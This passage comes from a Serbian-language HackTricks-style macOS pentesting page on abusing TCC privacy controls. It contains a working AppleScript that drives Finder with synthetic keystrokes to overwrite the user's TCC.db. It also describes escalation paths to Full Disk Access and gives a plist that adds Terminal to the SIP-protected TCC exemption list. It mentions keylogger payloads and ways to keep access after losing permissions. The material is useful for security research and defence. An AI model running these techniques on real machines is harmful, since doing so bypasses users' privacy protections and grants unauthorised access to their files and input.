Automatizacija nad **`System Events`** + Pristupačnost (uz korišćenje `kTCCServicePostEvent` i `kTCCServiceAccessibility`) omogućavaju slanje **pritisaka tastera procesima**. Na taj način možete zloupotrebiti Finder da izmenite korisničku TCC.db ili da dodelite FDA proizvoljnoj aplikaciji (mada za to može biti zatražena lozinka).

Primer kako Finder prepisuje korisničku TCC.db:

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility` do FDA\*

Pogledajte ovu stranicu za neke [**payload-e za zloupotrebu dozvola za pristupačnost**](macos-tcc-payloads.md#accessibility) koji, na primer, omogućavaju eskalaciju privilegija do FDA\* ili pokretanje keylogger-a.

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Endpoint Security Client do FDA**

Ako imate **`kTCCServiceEndpointSecurityClient`**, imate FDA. Kraj.

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>System Policy SysAdmin File do FDA

**`kTCCServiceSystemPolicySysAdminFiles`** omogućava da se **promeni** atribut **`NFSHomeDirectory`** korisnika, čime se menja njegova matična fascikla i stoga omogućava **zaobilaženje TCC-a**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>Korisnička TCC baza podataka do FDA

Ako dobijete **dozvole za upis** u **korisničku TCC** bazu podataka, **ne možete** sebi dodeliti dozvole **`FDA`**; to može samo baza podataka koja se nalazi na nivou sistema.

Ali **možete** sebi dodeliti **`Automation rights to Finder`** i zloupotrebiti prethodnu tehniku za eskalaciju do FDA\*.

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**FDA do TCC dozvola**

Naziv za **Full Disk Access** u TCC-u je **`kTCCServiceSystemPolicyAllFiles`**

Ne mislim da je ovo prava eskalacija privilegija, ali za slučaj da vam bude korisno: ako kontrolišete program koji ima FDA, možete **izmeniti korisničku TCC bazu podataka i dodeliti sebi bilo koji pristup**. Ovo može biti korisno kao tehnika za održavanje pristupa u slučaju da izgubite FDA dozvole.

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**Zaobilaženje SIP-a do zaobilaženja TCC-a**

Sistemska **TCC baza podataka** zaštićena je **SIP-om**, zbog čega će samo procesi sa **navedenim ovlašćenjima moći da je menjaju**. Stoga, ako napadač pronađe način da **zaobiđe SIP** za neku **datoteku** (odnosno može da izmeni datoteku zaštićenu SIP-om), moći će da:

- **Ukloni zaštitu** TCC baze podataka i dodeli sebi sve TCC dozvole. Na primer, mogao bi da zloupotrebi bilo koju od ovih datoteka:
  - Sistemsku TCC bazu podataka
  - REG.db
  - MDMOverrides.plist

Međutim, postoji još jedan način da se ovo **zaobilaženje SIP-a iskoristi za zaobilaženje TCC-a**: datoteka `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` predstavlja listu dozvoljenih aplikacija kojima je potreban izuzetak od TCC-a. Stoga, ako napadač može da **ukloni SIP zaštitu** sa ove datoteke i doda **sopstvenu aplikaciju**, ta aplikacija će moći da zaobiđe TCC.\
Na primer, da bi se dodao Terminal:

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>Zaobilaženje TCC-a


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Detaljna analiza macOS TCC.db - blog Rainforest QA](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - skripta za praćenje com.apple.macl (Gist autora brunerd)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [Praćenje i rešavanje problema sa com.apple.macl](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [Zaobilaženje zaštite privatnosti korisnika macOS TCC-a slučajno i namerno](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [Promena matičnog direktorijuma i zaobilaženje TCC-a, poznato i kao CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [SQL injekcija u TCC-u: i zašto (verovatno) nije predstavljala bezbednosni rizik (ovog puta)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [Lokacija i pribavljanje TCC.db na macOS-u](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [Konfigurisanje macOS App Sandbox-a](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [Pravo pristupa kameri](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Podešavanja sadržaja za upravljanje uređajima u okviru kontrole politike postavki privatnosti za Apple uređaje](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [Analiza upada u macOS od mamca do kompromitovanja](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
